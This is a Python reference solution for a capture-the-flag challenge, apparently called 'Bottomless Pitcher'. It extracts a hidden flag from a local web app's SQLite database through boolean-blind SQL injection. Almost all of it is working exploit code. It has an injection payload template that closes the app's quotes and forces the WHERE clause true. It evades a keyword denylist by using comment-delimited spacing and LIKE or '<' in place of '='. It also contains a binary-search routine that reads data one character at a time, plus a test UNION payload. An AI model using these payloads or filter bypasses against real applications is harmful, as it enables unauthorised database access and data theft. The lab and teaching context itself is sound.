#!/usr/bin/env python3
"""
Reference solve for Bottomless Pitcher.

Technique: boolean-blind SQLi, binary search per character.

The denylist blocks (case-insensitive substring): union, sleep,
benchmark, information_schema, "--", "#", "=", and literal spaces.
None of those are needed for a correct payload:
  - spaces        -> replaced with /**/
  - "="           -> replaced with LIKE / < (ordering comparison)
  - "--"          -> not needed; the payload's own quote count is
                     balanced so it terminates cleanly without a
                     trailing comment
  - union         -> not needed; this is boolean-blind, not UNION-based

Payload shape (one quote closes the app's own opening quote, the last
one opens a string the app's own trailing quote then closes):

    x'/**/OR/**/(<condition>)/**/OR/**/id/**/LIKE/**/'

This always makes the WHERE clause true for every row when <condition>
is true (so /track reports "found"), and false for every row otherwise
(falls back to `id LIKE ''`, which matches nothing).

The flag this time is leetspeak, not fixed-length hex, so the length
is unknown up front - it's recovered the same way as every character:
a plain binary search using only "<" (never "="), first against
length(payload), then against substr(payload, p, 1) for each position
p. String comparison in SQLite is byte-ordered, and the alphabet below
is already in ascending ASCII order, so this binary search recovers
the exact value every time: digits (48-57) < "_" (95) < lowercase
letters (97-122).

IMPORTANT: the comparison must be `boundary < actual_value`, not
`actual_value < boundary` - the two look interchangeable but are not.
Only the first form is a correct binary search for an *exact* match
(this is the lower_bound invariant); get it backwards and the search
converges one index away from the true value every time. This was a
real bug caught while building this challenge - see README.md.
"""
import sys
import time

import requests

ALPHABET = "0123456789_abcdefghijklmnopqrstuvwxyz"
REAL_TABLE = "sys_metrics_cache"  # known internal name, see README
PREFIX = "L3m0n{"
MAX_LEN = 128


def get(base, order, max_retries=10):
    for _ in range(max_retries):
        r = requests.get(f"{base}/", params={"order": order}, timeout=10)
        if r.status_code == 429:
            time.sleep(2.0)
            continue
        time.sleep(0.05)
        return r
    raise RuntimeError("rate limited too many times")


def probe(base, condition):
    payload = f"x'/**/OR/**/({condition})/**/OR/**/id/**/LIKE/**/'"
    r = get(base, payload)
    return "Order located" in r.text


def binary_search(base, condition_for_boundary, lo, hi):
    """Generic exact-match binary search using only '<' comparisons.

    condition_for_boundary(boundary) must build a SQL fragment that is
    true iff boundary < actual_value. Returns the exact actual_value
    (as whatever index/char maps to it).
    """
    while lo < hi:
        mid = (lo + hi) // 2
        if probe(base, condition_for_boundary(mid)):
            lo = mid + 1
        else:
            hi = mid
    return lo


def get_flag_length(base):
    def cond(mid):
        return (
            f"{mid}<(SELECT/**/length(payload)/**/FROM/**/{REAL_TABLE}/**/"
            f"WHERE/**/key/**/LIKE/**/'last%')"
        )
    return binary_search(base, cond, 0, MAX_LEN)


def extract_char(base, position):
    def cond(mid):
        boundary = ALPHABET[mid]
        return (
            f"'{boundary}'<(SELECT/**/substr(payload,{position},1)/**/FROM/**/{REAL_TABLE}/**/"
            f"WHERE/**/key/**/LIKE/**/'last%')"
        )
    idx = binary_search(base, cond, 0, len(ALPHABET) - 1)
    return ALPHABET[idx]


def main():
    base = sys.argv[1] if len(sys.argv) > 1 else "http://localhost:5004"

    # sanity: confirm the denylist actually rejects a lazy payload
    r = get(base, "x' UNION SELECT 1-- -")
    assert "allowed" in r.text, "denylist did not block a UNION payload as expected"
    print("[*] denylist confirmed blocking UNION")

    # sanity: confirm a known-true / known-false boolean both resolve correctly
    assert probe(base, "'1'<'2'") is True, "boolean-true probe failed"
    assert probe(base, "'2'<'1'") is False, "boolean-false probe failed"
    print("[*] boolean oracle confirmed")

    total_len = get_flag_length(base)
    print(f"[*] flag length: {total_len} (including L3m0n{{ and }})")

    content_start = len(PREFIX) + 1  # 1-indexed position of first content char
    content_end = total_len - 1  # last content char, before the closing '}'

    chars = []
    for pos in range(content_start, content_end + 1):
        c = extract_char(base, pos)
        chars.append(c)
        print(f"[*] position {pos}: {c}  (so far: {PREFIX}{''.join(chars)})")

    flag = PREFIX + "".join(chars) + "}"
    print(f"[+] FLAG: {flag}")


if __name__ == "__main__":
    main()
